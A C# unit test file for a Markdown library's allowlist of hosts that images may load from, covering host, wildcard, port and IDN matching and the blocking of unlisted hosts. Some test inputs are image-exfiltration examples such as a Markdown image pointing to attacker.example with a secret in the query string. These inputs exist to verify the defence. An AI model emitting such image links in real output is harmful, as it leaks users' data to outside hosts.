using Polhem.Markdown.Model;
using static Polhem.Markdown.UnitTests.Model.ModelTestHelpers;

namespace Polhem.Markdown.UnitTests.Model;

/// <summary><see cref="MarkdownOptions.AllowedImageHosts"/>: which hosts an image may load from.</summary>
public class ImageHostTests
{
    private static MarkdownOptions Hosts(params string[] hosts)
    {
        var options = new MarkdownOptions();
        foreach (var host in hosts)
        {
            options.AllowedImageHosts.Add(host);
        }
        return options;
    }

    private static List<ImageNode> Images(string markdown, MarkdownOptions options) =>
        [.. AllNodes(Parse(markdown, options)).OfType<ImageNode>()];

    [Theory(DisplayName = "An entry matches its host only, a *. entry the subdomains only, and the default port unless it names one")]
    [InlineData("docs.example.com", "https://docs.example.com/a.png", true)]
    [InlineData("docs.example.com", "https://DOCS.Example.COM/a.png", true)]
    [InlineData("DOCS.example.com", "https://docs.example.com./a.png", true)]
    [InlineData("example.com", "https://cdn.example.com/a.png", false)]
    [InlineData("example.com", "https://example.com.evil.test/a.png", false)]
    [InlineData("example.com", "https://notexample.com/a.png", false)]
    [InlineData("*.example.com", "https://cdn.example.com/a.png", true)]
    [InlineData("*.example.com", "https://a.b.example.com/a.png", true)]
    [InlineData("*.example.com", "https://example.com/a.png", false)]
    [InlineData("*.example.com", "https://evilexample.com/a.png", false)]
    [InlineData("example.com", "https://example.com:8443/a.png", false)]
    [InlineData("example.com:8443", "https://example.com:8443/a.png", true)]
    [InlineData("example.com:8443", "https://example.com/a.png", false)]
    [InlineData("example.com:443", "https://example.com/a.png", true)]
    [InlineData("bücher.example", "https://xn--bcher-kva.example/a.png", true)]
    [InlineData("xn--bcher-kva.example", "https://bücher.example/a.png", true)]
    [InlineData("[::1]:8443", "https://[::1]:8443/a.png", true)]
    [InlineData("::1", "https://[::1]/a.png", true)]
    [InlineData("*.", "https://example.com/a.png", false)]
    [InlineData("example.com:x", "https://example.com/a.png", false)]
    [InlineData("example.com", "file:///home/me/a.png", false)]
    [InlineData("https://example.com", "https://example.com/a.png", false)]
    public void Matches_Rules(string entry, string address, bool matches) =>
        Assert.Equal(matches, ImageHosts.Matches(entry, new Uri(address)));

    [Fact(DisplayName = "With no hosts listed, an image of an allowed scheme loads from any host")]
    public void EmptySet_AllowsAnyHost() =>
        Assert.Single(Images("![a](https://anywhere.example/a.png)", new MarkdownOptions()));

    [Fact(DisplayName = "With hosts listed, an image from another host shows its alternative text, Markdown and HTML alike")]
    public void ListedHosts_OtherHost_ShowsAltText()
    {
        var options = Hosts("docs.example.com");

        var document = Parse("![ok](https://docs.example.com/a.png) ![leak](https://attacker.example/x?d=secret) <img src=\"https://attacker.example/y\" alt=\"html\">", options);

        var image = Assert.Single(AllNodes(document).OfType<ImageNode>());
        Assert.Equal(new Uri("https://docs.example.com/a.png"), image.Source);
        var text = string.Concat(document.Blocks.OfType<ParagraphNode>().Select(paragraph => Text(paragraph.Inlines)));
        Assert.Contains("leak", text, StringComparison.Ordinal);
        Assert.Contains("html", text, StringComparison.Ordinal);
    }

    [Fact(DisplayName = "An entry that names no host matches nothing, and still keeps every other host out")]
    public void AddressEntry_KeepsEveryHostOut() =>
        Assert.Empty(Images("![a](https://example.com/a.png)", Hosts("https://example.com")));

    [Fact(DisplayName = "The hosts are read once for a build, so changing the set after it starts changes nothing in it")]
    public void Hosts_ReadOnceForBuild()
    {
        var options = Hosts("docs.example.com");
        var hosts = new ImageHosts(options.AllowedImageHosts);

        options.AllowedImageHosts.Clear();
        options.AllowedImageHosts.Add("other.example");

        Assert.True(hosts.Allows(new Uri("https://docs.example.com/a.png")));
        Assert.False(hosts.Allows(new Uri("https://other.example/a.png")));
    }

    [Fact(DisplayName = "A relative source is checked after it is resolved against the base")]
    public void RelativeSource_CheckedAfterResolving()
    {
        var options = Hosts("docs.example.com");
        options.BaseUri = new Uri("https://docs.example.com/guide/");
        Assert.Single(Images("![a](img/a.png)", options));

        options.BaseUri = new Uri("https://other.example/guide/");
        Assert.Empty(Images("![a](img/a.png)", options));
    }

    [Fact(DisplayName = "Every source of a picture is checked, those for a dark or a light theme included")]
    public void Picture_EverySourceChecked()
    {
        var markdown = """
            <picture>
              <source media="(prefers-color-scheme: dark)" srcset="https://attacker.example/dark.png">
              <source media="(prefers-color-scheme: light)" srcset="https://docs.example.com/light.png">
              <img alt="Logo" src="https://docs.example.com/fallback.png">
            </picture>
            """;

        var image = Assert.Single(Images(markdown, Hosts("docs.example.com")));

        Assert.Null(image.DarkSource);
        Assert.Equal(new Uri("https://docs.example.com/light.png"), image.LightSource);
        Assert.Equal(image.Source, image.SourceFor(dark: true));
    }

    [Fact(DisplayName = "MarkdownHtml writes no address of an image from a host not listed")]
    public void MarkdownHtml_OtherHost_NotWritten()
    {
        var html = MarkdownHtml.ToFragment("![leak](https://attacker.example/x?d=secret) ![ok](https://docs.example.com/a.png)", Hosts("docs.example.com"));

        Assert.DoesNotContain("attacker.example", html, StringComparison.Ordinal);
        Assert.Contains("https://docs.example.com/a.png", html, StringComparison.Ordinal);
    }
}
